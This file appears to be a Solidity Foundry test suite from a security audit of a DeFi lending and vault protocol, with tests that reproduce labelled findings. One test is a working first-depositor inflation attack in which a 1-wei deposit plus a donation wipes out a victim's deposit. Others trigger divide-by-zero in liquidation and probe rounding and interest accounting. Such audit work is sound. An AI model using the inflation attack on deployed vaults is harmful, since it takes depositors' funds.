// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.28;

import { TestDeployer } from "../deploy/TestDeployer.sol";
import { MockNetworkMiddleware } from "../mocks/MockNetworkMiddleware.sol";
import { Lender } from "../../contracts/lendingPool/Lender.sol";
import { DebtToken } from "../../contracts/lendingPool/tokens/DebtToken.sol";
import { Delegation } from "../../contracts/delegation/Delegation.sol";
import { Vault } from "../../contracts/vault/Vault.sol";
import { Minter } from "../../contracts/vault/Minter.sol";
import { IMinter } from "../../contracts/interfaces/IMinter.sol";
import { ILender } from "../../contracts/lendingPool/../interfaces/ILender.sol";
import { ERC1967Proxy } from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { stdError } from "forge-std/StdError.sol";
import { console } from "forge-std/console.sol";

contract P2MockTest is TestDeployer {
    address holder = makeAddr("p2_holder");
    address a0;
    address a1;

    function useMockBackingNetwork() internal pure override returns (bool) {
        return true;
    }

    function setUp() public {
        _deployCapTestEnvironment();
        _initTestUserMintCapToken(usdVault, holder, 50_000e18);
        a0 = env.testUsers.agents[0];
        a1 = env.testUsers.agents[1];
    }

    // A-S29 (dup of C-03/D-06): StakedCap first-depositor inflation via donate + notify
    function test_AS29_stakedCapInflation() public {
        address attacker = makeAddr("attacker");
        address victim = makeAddr("victim");
        vm.startPrank(holder);
        IERC20(address(cUSD)).transfer(attacker, 1000e18 + 1);
        IERC20(address(cUSD)).transfer(victim, 500e18);
        vm.stopPrank();
        vm.startPrank(attacker);
        IERC20(address(cUSD)).approve(address(scUSD), 1);
        scUSD.deposit(1, attacker);
        IERC20(address(cUSD)).transfer(address(scUSD), 1000e18);
        scUSD.notify();
        vm.stopPrank();
        vm.warp(block.timestamp + scUSD.lockDuration() + 1);
        vm.startPrank(victim);
        IERC20(address(cUSD)).approve(address(scUSD), 500e18);
        uint256 shares = scUSD.deposit(500e18, victim);
        vm.stopPrank();
        assertEq(shares, 0); // victim's 500 cUSD gone
        console.log("attacker can redeem", scUSD.previewRedeem(scUSD.balanceOf(attacker)));
        assertApproxEqAbs(scUSD.previewRedeem(scUSD.balanceOf(attacker)), 750e18, 1); // virtual share eats half: grief, not profit
    }

    // C-S06: removeAsset deletes ReserveData but the per-agent mappings survive; values are 0 when the
    // debt supply is 0 (required by validateRemoveAsset), so a re-add starts clean.
    function test_CS06_removeReaddAsset_noStaleInterest() public {
        vm.prank(a0);
        lender.borrow(address(usdt), 1000e6, a0);
        vm.warp(block.timestamp + 30 days);
        usdt.mint(a0, 2000e6);
        vm.startPrank(a0);
        usdt.approve(address(lender), type(uint256).max);
        lender.repay(address(usdt), type(uint256).max, a0);
        vm.stopPrank();
        (,, address debtToken,,,,) = lender.reservesData(address(usdt));
        assertEq(IERC20(debtToken).totalSupply(), 0);
        vm.startPrank(env.users.lender_admin);
        lender.removeAsset(address(usdt));
        lender.addAsset(
            ILender.AddAssetParams({
                asset: address(usdt),
                vault: address(cUSD),
                debtToken: debtToken,
                interestReceiver: address(cUSDFeeAuction),
                bonusCap: 0.1e27,
                minBorrow: 100e6
            })
        );
        lender.pauseAsset(address(usdt), false);
        vm.stopPrank();
        assertEq(lender.unrealizedInterest(a0, address(usdt)), 0);
        vm.warp(block.timestamp + 30 days); // gap while asset was "removed"
        vm.prank(a0);
        lender.borrow(address(usdt), 1000e6, a0);
        assertEq(lender.accruedRestakerInterest(a0, address(usdt)), 0); // no interest for the gap
        assertEq(lender.debt(a0, address(usdt)), 1000e6);
    }

    // D-S18 (replays: odd split) / C-S07 (does not replay: shortfall is not shifted to stcUSD)
    function test_DS18_CS07_repaySplit() public {
        vm.prank(a0);
        lender.borrow(address(usdc), 5000e6, a0);
        vm.prank(a1);
        lender.borrow(address(usdc), 5000e6, a1);
        vm.warp(block.timestamp + 365 days);
        lender.realizeRestakerInterest(a0, address(usdc));
        lender.realizeRestakerInterest(a1, address(usdc));
        uint256 fa0 = usdc.balanceOf(address(cUSDFeeAuction));
        uint256 owed0 = lender.debt(a0, address(usdc));
        usdc.mint(a0, owed0);
        vm.startPrank(a0);
        usdc.approve(address(lender), type(uint256).max);
        lender.repay(address(usdc), type(uint256).max, a0);
        vm.stopPrank();
        uint256 faAfterRepay = usdc.balanceOf(address(cUSDFeeAuction)) - fa0;
        uint256 realizable = lender.maxRealization(address(usdc));
        console.log("agent0 paid", owed0, "fee auction got on repay", faAfterRepay);
        console.log("realizable after repay", realizable);
        assertEq(faAfterRepay, 0); // agent0's vault interest went to the vault as principal
        // agent1 defaults (never repays). Interest is still realizable by anyone for stcUSD:
        lender.realizeInterest(address(usdc));
        uint256 faTotal = usdc.balanceOf(address(cUSDFeeAuction)) - fa0;
        console.log("fee auction after realizeInterest", faTotal);
        assertEq(faTotal, realizable);
        assertGt(faTotal, (owed0 - 5000e6) * 2 * 6 / 10); // covers interest of BOTH agents (vault part)
        assertEq(cUSD.totalBorrows(address(usdc)), lender.debt(a1, address(usdc)) - lender.unrealizedInterest(a1, address(usdc)));
    }

    // D-S14: second Lender instance with targetHealth = 1e27 (allowed: `_targetHealth < 1e27` reverts) and
    // an agent with liquidationThreshold = 1e27 (allowed: `> 1e27` reverts) -> maxLiquidatable / liquidate
    // divide by zero.
    function test_DS14_targetHealthEqualsLT_divByZero() public {
        vm.startPrank(env.users.deployer);
        Lender l2 = Lender(address(new ERC1967Proxy(address(new Lender()), "")));
        l2.initialize(env.infra.accessControl, env.infra.delegation, env.infra.oracle, 1e27, 1 hours, 1 days, 0.1e27, 0.9e27);
        DebtToken d2 = DebtToken(address(new ERC1967Proxy(env.implems.debtToken, "")));
        d2.initialize(env.infra.accessControl, address(usdc), env.infra.oracle);
        vm.stopPrank();
        _grantAccess(Lender.addAsset.selector, address(l2), address(this));
        _grantAccess(Lender.pauseAsset.selector, address(l2), address(this));
        _grantAccess(DebtToken.mint.selector, address(d2), address(l2));
        _grantAccess(DebtToken.burn.selector, address(d2), address(l2));
        _grantAccess(Vault.borrow.selector, address(cUSD), address(l2));
        _grantAccess(Vault.repay.selector, address(cUSD), address(l2));
        _grantAccess(Delegation.setLastBorrow.selector, address(delegation), address(l2));
        _grantAccess(Delegation.slash.selector, address(delegation), address(l2));
        l2.addAsset(
            ILender.AddAssetParams({
                asset: address(usdc),
                vault: address(cUSD),
                debtToken: address(d2),
                interestReceiver: address(cUSDFeeAuction),
                bonusCap: 0.1e27,
                minBorrow: 100e6
            })
        );
        l2.pauseAsset(address(usdc), false);
        address ag = env.testUsers.agents[2];
        vm.prank(env.users.delegation_admin);
        delegation.modifyAgent(ag, 0.9e27, 1e27);
        MockNetworkMiddleware mw = MockNetworkMiddleware(env.symbiotic.networkAdapter.networkMiddleware);
        mw.setMockCoverage(ag, 10_000e8);
        mw.setMockSlashableCollateral(ag, 10_000e8);
        vm.prank(ag);
        l2.borrow(address(usdc), 8000e6, ag);
        mw.setMockCoverage(ag, 7_000e8); // health 0.875
        mw.setMockSlashableCollateral(ag, 7_000e8);
        vm.expectRevert(stdError.divisionError);
        l2.maxLiquidatable(ag, address(usdc));
        l2.openLiquidation(ag);
        vm.warp(block.timestamp + 2 hours);
        usdc.mint(address(this), 10_000e6);
        usdc.approve(address(l2), type(uint256).max);
        vm.expectRevert(stdError.divisionError);
        l2.liquidate(ag, address(usdc), 1000e6);
    }

    // D-S17: setFeeData accepts burnKink > optimal > mintKink; no underflow results because the
    // branches that subtract are only entered when the order is the expected one.
    function test_DS17_invertedKinks_noUnderflow() public {
        vm.prank(env.users.lender_admin);
        Minter(address(cUSD)).setFeeData(
            address(usdc),
            IMinter.FeeData({
                minMintFee: 0.005e27,
                slope0: 0.01e27,
                slope1: 0.5e27,
                mintKinkRatio: 0.2e27,
                burnKinkRatio: 0.8e27,
                optimalRatio: 0.5e27
            })
        );
        usdc.mint(address(this), 100_000e6);
        usdc.approve(address(cUSD), type(uint256).max);
        uint256[4] memory sizes = [uint256(1e6), 5000e6, 20_000e6, 60_000e6];
        for (uint256 i; i < 4; i++) {
            cUSD.mint(address(usdc), sizes[i], 0, address(this), block.timestamp);
        }
        uint256 bal = IERC20(address(cUSD)).balanceOf(address(this));
        cUSD.burn(address(usdc), bal / 2, 0, address(this), block.timestamp);
        cUSD.burn(address(usdc), 1e18, 0, address(this), block.timestamp);
    }

    // D-S19: value kept in 8-decimal USD; an 18-dec asset loses < 1e-8 USD per call
    function test_DS19_eightDecimalTruncation() public {
        usdx.mint(address(this), 1e18);
        usdx.approve(address(cUSD), type(uint256).max);
        uint256 out = cUSD.mint(address(usdx), 2e10 - 1, 0, address(this), block.timestamp); // $1.9999999999e-8
        console.log("cUSD out for 2e10-1 wei USDx", out);
        assertLe(out, 1e10); // valued at $1e-8: ~1e10 wei (~1e-8 USD) lost
        try cUSD.mint(address(usdx), 1e10 - 1, 0, address(this), block.timestamp) returns (uint256 o) {
            console.log("cUSD out for 1e10-1 wei", o);
            assertEq(o, 0);
        } catch {
            console.log("mint of 1e10-1 wei reverts");
        }
    }
}
